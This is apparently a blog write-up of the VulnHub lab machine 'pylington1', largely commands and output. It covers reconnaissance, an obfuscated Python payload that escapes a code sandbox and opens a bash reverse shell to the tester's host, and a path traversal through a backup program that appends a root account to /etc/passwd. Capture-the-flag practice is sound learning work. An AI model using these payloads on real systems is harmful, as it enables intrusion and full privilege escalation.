---
date: 2025-02-09T20:05:34+08:00
title : 'VulnHub-pylington1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sT -sVC -O 192.168.1.69 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.5 (protocol 2.0)
| ssh-hostkey:
|   3072 bf:ba:23:4e:69:37:69:9f:23:ae:21:35:98:4d:39:fa (RSA)
|   256 ed:95:53:52:ef:70:1f:c0:0e:3c:d8:be:35:fc:3a:93 (ECDSA)
|_  256 2d:b8:b0:88:52:83:7b:00:47:31:a4:76:2b:3d:7d:28 (ED25519)
80/tcp open  http    Apache httpd 2.4.46 ((Unix) mod_wsgi/4.7.1 Python/3.9)
|_http-generator: Jekyll v4.1.1
|_http-title: Pylington Cloud | The best way to run Python.
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.46 (Unix) mod_wsgi/4.7.1 Python/3.9
| http-robots.txt: 3 disallowed entries
|_/register /login /zbir7mn240soxhicso2z
MAC Address: 08:00:27:37:6A:B6 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

$ gobuster dir -u http://192.168.1.69/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip
/index.html           (Status: 200) [Size: 4065]
/register             (Status: 301) [Size: 237] [--> http://192.168.1.69/register/]
/assets               (Status: 301) [Size: 235] [--> http://192.168.1.69/assets/]
Progress: 6228 / 1102735 (0.56%)[ERROR] Get "http://192.168.1.69/login": context deadline exceeded (Client.Timeout exceeded while awaiting headers)
/404.html             (Status: 200) [Size: 3305]
/robots.txt           (Status: 200) [Size: 83]

$ curl 'http://192.168.1.69/robots.txt'
User-agent: *
Disallow: /register
Disallow: /login
Disallow: /zbir7mn240soxhicso2z
```

![截图 1](assets/001.png)

获得一组凭据:

```text
steve:bvbkukHAeVxtjjVH
```

![截图 2](assets/002.png)

![截图 3](assets/003.png)

点击 Welcome back, Steve!

![截图 4](assets/004.png)

![截图 5](assets/005.png)

![截图 6](assets/006.png)

```text
getattr(
    getattr(__builtins__, '__imp' + 'ort__')('o' + 's'),
    'sy' + 'stem'
)('bash -c "bash -i >& /dev/tcp/192.168.1.32/1234 0>&1"')

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.69] 48842
bash: cannot set terminal process group (188): Inappropriate ioctl for device
bash: no job control in this shell

[http@archlinux /]$ id
uid=33(http) gid=33(http) groups=33(http)

[http@archlinux /]$ cat /etc/passwd
root:x:0:0::/root:/bin/bash
bin:x:1:1::/:/usr/bin/nologin
daemon:x:2:2::/:/usr/bin/nologin
mail:x:8:12::/var/spool/mail:/usr/bin/nologin
ftp:x:14:11::/srv/ftp:/usr/bin/nologin
http:x:33:33::/srv/http:/usr/bin/nologin
nobody:x:65534:65534:Nobody:/:/usr/bin/nologin
dbus:x:81:81:System Message Bus:/:/usr/bin/nologin
systemd-journal-remote:x:981:981:systemd Journal Remote:/:/usr/bin/nologin
systemd-network:x:980:980:systemd Network Management:/:/usr/bin/nologin
systemd-oom:x:979:979:systemd Userspace OOM Killer:/:/usr/bin/nologin
systemd-resolve:x:978:978:systemd Resolver:/:/usr/bin/nologin
systemd-timesync:x:977:977:systemd Time Synchronization:/:/usr/bin/nologin
systemd-coredump:x:976:976:systemd Core Dumper:/:/usr/bin/nologin
uuidd:x:68:68::/:/usr/bin/nologin
dhcpcd:x:975:975:dhcpcd privilege separation:/:/usr/bin/nologin
py:x:1000:1000::/home/py:/bin/bash
git:x:974:974:git daemon user:/:/usr/bin/git-shell
redis:x:973:973:Redis in-memory data structure store:/var/lib/redis:/usr/bin/nologin

[http@archlinux py]$ cat typing.cc
#include <iostream>
#include <string>
#include <iterator>
#include <fstream>
#include <algorithm>

int main(){
    std::cout<<"Let's play a game! If you can type the sentence below, then I'll tell you my password.\n\n";

    std::string text="the quick brown fox jumps over the lazy dog";


    std::cout<<text<<'\n';

    std::string line;
    std::getline(std::cin,line);

    if(line==text){
        std::ifstream password_file("/home/py/password.txt");
        std::istreambuf_iterator<char> buf_it(password_file),buf_end;
        std::ostreambuf_iterator<char> out_it (std::cout);
        std::copy(buf_it,buf_end,out_it);
    }
    else{
        std::cout<<"WRONG!!!\n";
    }
}
```

意思是

如果line等于text，就读取/home/py/password.txt文件的内容并输出；否则输出错误。

```text
[http@archlinux py]$ ./typing
Let's play a game! If you can type the sentence below, then I'll tell you my password.

the quick brown fox jumps over the lazy dog
the quick brown fox jumps over the lazy dog
54ezhCGaJV

[http@archlinux py]$ su py
Password: 54ezhCGaJV

[http@archlinux py]$ cat user.txt
ee11cbb19052e40b07aac0ca060c23ee

[http@archlinux py]$ id
uid=1000(py) gid=1000(py) groups=1000(py)

[http@archlinux py]$ chmod 777 /home/py

[py@archlinux secret_stuff]$ cat backup.cc
#include <iostream>
#include <string>
#include <fstream>

int main(){
    std::cout<<"Enter a line of text to back up: ";
    std::string line;
    std::getline(std::cin,line);
    std::string path;
    std::cout<<"Enter a file to append the text to (must be inside the /srv/backups directory): ";
    std::getline(std::cin,path);

    if(!path.starts_with("/srv/backups/")){
        std::cout<<"The file must be inside the /srv/backups directory!\n";
    }
    else{
        std::ofstream backup_file(path,std::ios_base::app);
        backup_file<<line<<'\n';
    }

    return 0;


}

$ openssl passwd 12345
$1$vbOUcDJp$ymy.4Qgz2rvWKxeaBkXSR/
```

构造 payload

```text
hacker:$1$vbOUcDJp$ymy.4Qgz2rvWKxeaBkXSR/:0:0:hacker:/root:/bin/bash
/srv/backups/../../etc/passwd

[py@archlinux secret_stuff]$ ./backup
Enter a line of text to back up: hacker:$1$vbOUcDJp$ymy.4Qgz2rvWKxeaBkXSR/:0:0:hacker:/root:/bin/bash
Enter a file to append the text to (must be inside the /srv/backups directory): /srv/backups/../../etc/passwd

[py@archlinux secret_stuff]$ su hacker
Password: 12345
[root@archlinux secret_stuff]# id
uid=0(root) gid=0(root) groups=0(root)

[root@archlinux ~]# cat root.txt
63a9f0ea7bb98050796b649e85481845
```
